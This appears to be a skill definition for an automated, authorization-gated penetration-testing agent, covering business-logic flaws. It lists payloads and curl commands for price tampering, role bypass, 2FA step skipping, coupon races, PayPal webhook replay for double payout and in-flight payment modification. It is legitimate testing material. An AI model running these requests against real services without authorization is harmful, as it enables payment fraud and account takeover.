---
skill_id: skill.family.business_logic
name: Business Logic / Numeric
version: 1.1.0
category: vulnerability_testing
family_id: business_logic
phase_ids:
- P12
- P13
- P16
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- bl-test
optional_tools:
- business_logic_probe
- arjun
- ffuf-post
fallback_tools:
- business_logic_probe
- arjun
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.business_logic
aliases:
- business logic
- numeric validation
- negative quantity
- coupon forge
- logic flaw
- price manipulation
- rate limit
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica business_logic (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Business Logic / Numeric — Fluxo abusado de forma não prevista (etapa pulada, valor negativo, invariante violado) com prova request/response.

Família canônica `business_logic` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.business_logic`.

# When To Use

- Fase(s) primária(s): P13
- Fases relacionadas: P12, P13, P16
- Gatilhos/aliases: business logic, numeric validation, negative quantity, coupon forge, logic flaw, price manipulation, rate limit

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `bl-test`

# Execution Strategy

1. pular etapa do fluxo (ex.: pagamento) chamando a etapa final diretamente
2. valor negativo/zero em quantidade, preço, desconto
3. invariantes: soma de partes = total, saldo nunca negativo, cupom único

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| bl-test | matriz valor/fluxo | stage 1 |
| business_logic_probe | invariantes do portfólio | stage 2 |

# Payload Candidates

- `quantidade=-1`
- `preço=0.01`
- `cupom repetido em paralelo`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: invariante violado com request/response completo e estado revertido
- weak: campo aceito sem efeito observável no estado

Política de evidência: business_logic: exigir efeito observável; campo aceito sem efeito = candidate

# Validation Logic

- **Sinal de confirmação**: Fluxo abusado de forma não prevista (etapa pulada, valor negativo, invariante violado) com prova request/response.
- **Método seguro**: Violar invariante documentado com transação inócua — sem fraude real.
- **Ferramentas de confirmação**: `bl-test`, `business_logic_probe`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.business_logic": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "business_logic"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.business_logic) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.business_logic — Business Logic and Secure Design Risk Validation

> Fonte: `skills/vulnerability_testing/business_logic.md` (superseded_by skill.family.business_logic)

### Objective

Validate business-logic, secure-design and privilege-boundary risk through controlled workflow comparisons with real server-side state verification — not generic payload scanning.

### When To Use

Use when reports or memory mention:
- Price or quantity manipulation (negative values, fractional amounts, parameter tampering)
- Privilege escalation (read-only user performing write action, role parameter bypass)
- 2FA bypass, OTP reuse, login-state confusion
- Free premium access (feature flag bypass, plan check absence)
- Workflow step skipping (checkout without payment, approval without review)
- Race/TOCTOU behavior or missing workflow validation
- User deletion inconsistencies, stale session abuse

### Preconditions

- Workflow is authorized and can be exercised with test accounts or disposable objects.
- Expected role/state boundaries are understood.
- Any state change is low-impact and reversible.
- At least one test account per role level exists.

### Offensive Reasoning

- O que essa descoberta pode permitir? Unauthorized workflow state or privilege changes.
- Isso pode gerar pivo? Yes, if a lower role can approve, delete, disclose or modify privileged resources.
- Isso pode expor credenciais? Indirectly if workflow abuse grants access to secrets.
- Isso pode aumentar superficie? Yes, it reveals business-state assumptions not visible to scanners.
- Isso pode virar attack path? Yes, workflow abuse often chains to account takeover or data exposure.

Common HackerOne patterns:
- **Price manipulation**: Send `quantity=-1` or `price=0.01` in cart/order API; if accepted, item is free or credit is added.
- **Privilege escalation**: Change `role=viewer` to `role=admin` in a POST body or JWT and repeat the request.
- **2FA bypass**: After password auth (step 1), directly access the authenticated endpoint skipping OTP step 2.
- **Free premium**: Intercept subscription upgrade response, change `"plan":"free"` to `"plan":"premium"` and replay or manipulate the `X-Plan` header.
- **Workflow skip**: In a multi-step checkout, replay the final confirmation step without completing the payment step.
- **Race condition**: Send two concurrent coupon-redemption requests; if both succeed the coupon was used twice.

### Execution Strategy

1. **Reconstruct the workflow**: From report facts, identify the steps (e.g., Step 1: login → Step 2: add to cart → Step 3: apply coupon → Step 4: pay → Step 5: confirm).
2. **Capture baseline**: As the legitimate authorized user/role, capture the full request/response for each workflow step. Record status codes, response fields and server-side state.
3. **Identify the boundary to probe**: Choose the specific parameter, step, or role that the report suggests is unchecked. Examples:
   - Parameter: `quantity`, `price`, `role`, `plan`, `discount_code`
   - Step: skip step N and go directly to step N+2
   - Role: replay a privileged action with a lower-role session token
4. **Send the boundary request**: Replay only the target step with the manipulated parameter or lower-role session. Use `curl -b` for session cookies.
5. **Run the negative control**: Send the same boundary request with a clearly invalid value (e.g., `quantity=abc`, or an expired/invalid session). Confirm the server rejects it.
6. **Verify server-side state**: If the boundary request succeeded, check whether the state change persisted (e.g., GET the order, check the cart, verify the role in the profile API). UI-only success without server-side delta is not a finding.

### Tool Mapping

- curl: controlled workflow requests with session cookies.
- curl-headers: session and role boundary observations, response header delta.
- manual_review: assess business impact and ambiguity.
- manual_http_probe: fallback for browser-only workflows.
- browser-xss (chromium headless): ANALISADOR CLIENT-SIDE para fluxos que só
  existem no navegador (SPA multi-etapa, validação de saldo/preço só no client,
  state em JS). Use a mesma disciplina de execução de [skill.vuln.xss]: tempo
  real, sem `--virtual-time-budget`; evidência = mudança de estado observável
  server-side (read-back), nunca "o navegador rodou".

### Payload Candidates

**Price/quantity manipulation:**
```
quantity=-1
quantity=0
price=0.01
amount=0.00
total=0
discount=100
```

**Role/privilege parameter bypass:**
```
role=admin
role=superuser
is_admin=true
plan=premium
subscription_type=enterprise
```

**Workflow step skip — replay final step without prerequisites:**
```
POST /checkout/confirm
Authorization: Bearer <token_from_step1>
### Skip payment step, send confirm directly
```

**2FA bypass — skip OTP step:**
```
### After POST /auth/password (step 1 succeeds), immediately try:
GET /dashboard
Cookie: session=<session_from_step1>
### If 200 and authenticated content returned: bypass confirmed
```

**Coupon/gift card double-spend (document plan, do not auto-execute):**
```
### Plan only: two concurrent POST /redeem with same code
### Requires human-reviewed Turbo Intruder / curl parallel
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Expected evidence must include baseline, boundary attempt, state delta and negative control. Document the workflow steps as a numbered list before sending any request.

### Expected Evidence

For each validation attempt, persist an Evidence record with:

- `workflow_steps`: numbered list of the expected legitimate flow.
- `role_or_session_used`: which account/role was used for baseline vs boundary attempt.
- `baseline_request_response`: method, URL, headers, body, status and relevant response fields for the legitimate path.
- `boundary_request_response`: exact request with manipulated parameter/role/step, response status, body and any error.
- `negative_control_request_response`: request with invalid/obviously-wrong value, response showing the server does enforce some validation.
- `server_side_state_delta`: result of a follow-up read request (GET) confirming whether the server accepted or rejected the boundary change.
- `impact_classification`: what the successful boundary breach would allow (financial, data access, privilege, workflow bypass).

**HOW to capture each item:**

```bash
### 1. Baseline (authorized)
curl -s -X POST https://target.com/api/order \
  -H "Cookie: session=AUTHORIZED_SESSION" \
  -H "Content-Type: application/json" \
  -d '{"quantity":1,"price":10.00}' \
  -w "\n--- STATUS: %{http_code} ---\n" | tee baseline_response.txt

### 2. Boundary attempt (manipulated quantity)
curl -s -X POST https://target.com/api/order \
  -H "Cookie: session=AUTHORIZED_SESSION" \
  -H "Content-Type: application/json" \
  -d '{"quantity":-1,"price":10.00}' \
  -w "\n--- STATUS: %{http_code} ---\n" | tee boundary_response.txt

### 3. Negative control (invalid type)
curl -s -X POST https://target.com/api/order \
  -H "Cookie: session=AUTHORIZED_SESSION" \
  -H "Content-Type: application/json" \
  -d '{"quantity":"abc","price":10.00}' \
  -w "\n--- STATUS: %{http_code} ---\n" | tee negative_control.txt

### 4. Server-side state verification (confirm delta persisted)
curl -s -X GET https://target.com/api/orders/latest \
  -H "Cookie: session=AUTHORIZED_SESSION" | tee state_delta.txt
```

### Validation Logic

**HOW to validate — step by step:**

1. **Compare boundary_response vs baseline_response**: If the boundary request received a 2xx or the same success response as the baseline, the server accepted the manipulated value.
2. **Check server_side_state_delta**: If the follow-up GET confirms the manipulated state persisted (e.g., order total is 0, role is admin, coupon was applied twice), the finding is `validated`.
3. **Check negative_control**: If the negative control also succeeds, this may be a permissive API and the finding is less certain — document as `partial` unless the boundary value produces a clearly different state.

Status decisions:
- `validated`: boundary request accepted by server AND server-side state change confirmed via follow-up GET. Both required.
- `partial`: boundary request returns 2xx but state delta cannot be confirmed (e.g., no GET endpoint available), OR response differs from baseline but impact is ambiguous.
- `inconclusive`: boundary request rejected (4xx/5xx), negative control also rejected, no delta observable.
- `blocked`: workflow requires destructive action, real payment, or non-reversible real-user state change.

**Specific indicators per attack class:**
- **Price manipulation validated**: order total in GET response shows $0 or negative credit.
- **Privilege escalation validated**: GET /profile or subsequent action returns data/actions only available to higher role.
- **2FA bypass validated**: GET /dashboard with step-1 session returns 200 with authenticated content.
- **Workflow skip validated**: confirmation endpoint returns success without intermediate step being recorded.
- **Free premium validated**: GET /features or /subscription shows premium plan without payment record.

### Retry Strategy

Retry with alternate role, state or order only when test data remains safe. Escalate low-confidence impact to human review. On retry:
- Change the parameter name (try `total` if `price` was rejected, try `role_id` if `role` was rejected).
- Try the same manipulation via a different HTTP method (PUT vs POST).
- Try embedding the parameter in a nested JSON object if the flat version was validated.

#### reddelexc Techniques (2.1.0)

##### Currency Arbitrage Exploit
```
1. Platform supports multiple currencies (USD, EUR, GBP)
2. Buy credits in a weak currency → receive credits at 1:1 ratio
3. Spend credits in a strong currency → extract more value than paid
Example: Pay €1 EUR → receive 100 credits → redeem 100 credits = $1.20 USD → profit $0.20 per iteration
```
Identify by: mapping currency conversion endpoints, credit purchase prices across currencies, redemption values.

##### Ethereum/Crypto Account Balance Manipulation
```bash
### On blockchain-integrated platforms, test if on-chain balance reads are validated server-side
### Modify the `balance` field in API responses to confirm no server-side validation
curl -X POST 'https://target.com/api/withdraw'   -d '{"amount": 999999, "currency": "ETH"}'  # Test exceeding actual balance
### If platform relies on client-side balance check → manipulation possible
```

##### "Report as Abuse" → Unauthorized Content Deletion
```bash
### Submit report-as-abuse on content owned by another user
### Check if the report directly triggers deletion without moderator review
curl -X POST 'https://target.com/api/content/12345/report'   -d '{"reason": "spam"}' -H "Authorization: Bearer $OWN_TOKEN"
### If content is immediately deleted (not queued for review) → privilege escalation
```

##### Notification System → Unauthorized Data Disclosure
```bash
### Trigger notifications for other users' events by crafting specific API requests
### Example: mention @user in a project they don't have access to → notification reveals project existence
curl -X POST 'https://target.com/api/projects/PRIVATE_ID/comments'   -d '{"body": "@victim"}' -H "Authorization: Bearer $TOKEN"
### Check victim's notification: does it reveal the private project title/content?
```

#### codebygk Techniques (3.0.0)

##### Double Payout via PayPal Business Logic ($10,000)
Payment flows with async confirmation are vulnerable to double-spend:
```bash
### Pattern: initiate payment → receive confirmation → system grants value
### If payment status is checked before provider confirms, or callback can be replayed:
### Step 1: initiate a purchase/payout
curl -s -X POST "https://target.com/api/checkout" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"amount":100,"method":"paypal"}'
### Step 2: capture the payment confirmation callback URL/webhook
### Step 3: replay the webhook twice rapidly (race condition on idempotency check)
curl -s -X POST "https://target.com/webhooks/paypal" \
  -H "PayPal-Transmission-Id: same-id-replayed" \
  -d '{"event_type":"PAYMENT.CAPTURE.COMPLETED","resource":{"id":"same-tx-id"}}'
### Two 200 responses = idempotency key not enforced → double credit
```

##### In-Flight Payment Data Modification (Smart2Pay — $7,500)
Requests to payment providers routed through app server can be modified:
```bash
### Pattern: payment request goes Client → App Server → Payment Provider
### If app server adds/modifies amount after client sends it:
### Test with proxy: intercept request from app to payment provider
### Change amount=100 to amount=1 in transit (Burp Suite / mitmproxy)
### Or: modify currency code to one with lower value
mitmproxy --mode upstream:https://payment.smart2pay.com \
  -s /tmp/modify_amount.py
### Script: modify amount field in request body before forwarding
### If payment is accepted at modified amount → business logic flaw
```

### Chaining Opportunities

- Business logic to privilege escalation.
- Workflow abuse to data exposure.
- TOCTOU to unauthorized action.
- Price manipulation to financial fraud risk.
- 2FA bypass to account takeover.

### False Positive Controls

- Compare roles or states with baseline.
- Verify server-side state via follow-up GET, not only UI or response body.
- Use invalid transition negative control.
- Confirm the manipulated value is not an intentionally allowed feature (e.g., some platforms allow zero-cost items for internal users).

### Post-Execution Updates

Update hypotheses, attack paths, memory and report limitations.

#### Changelog

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: Double payout via PayPal webhook replay ($10k), in-flight payment modification via proxy (Smart2Pay $7.5k).
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: currency arbitrage exploit, Ethereum balance manipulation, report-as-abuse deletion escalation, notification data disclosure from reddelexc TOPBUSINESSLOGIC.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Price manipulation (negative quantities), 2FA bypass, privilege parameter bypass, free premium, workflow step skip patterns from HackerOne TOPBUSINESSLOGIC.
- Added: HOW-TO validation steps, specific payload candidates, HOW to capture each evidence item with curl commands.
- Added: server-side state verification requirement (not just response body).
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: gist-risk-coverage-2026-05-20
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
